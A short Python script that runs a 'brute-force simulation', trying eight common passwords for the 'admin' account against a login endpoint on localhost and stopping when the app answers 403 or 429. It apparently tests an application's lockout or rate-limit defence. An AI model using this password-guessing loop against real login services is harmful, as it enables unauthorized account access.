import time
import requests

TARGET_URL = "http://127.0.0.1:5000/login"
USERNAME = "admin"
PASSWORDS = [
    "123456",
    "password",
    "admin123",
    "letmein",
    "qwerty",
    "welcome",
    "password123",
    "root",
]

print(f"[*] Starting brute-force simulation against {TARGET_URL}\n")

for i, pwd in enumerate(PASSWORDS, start=1):
  try:
    response = requests.post(
        TARGET_URL,
        data={"username": USERNAME, "password": pwd},
        timeout=5,
    )
    print(f"[{i}] Tried '{pwd}' -> Status: {response.status_code}")

    if response.status_code in (403, 429):
      print(f"[!] Blocked by app defense (HTTP {response.status_code}).")
      break
  except requests.exceptions.RequestException as e:
    print(f"[x] Connection error: {e}")
    break

  time.sleep(0.3)

print("\n[*] Brute-force simulation finished.")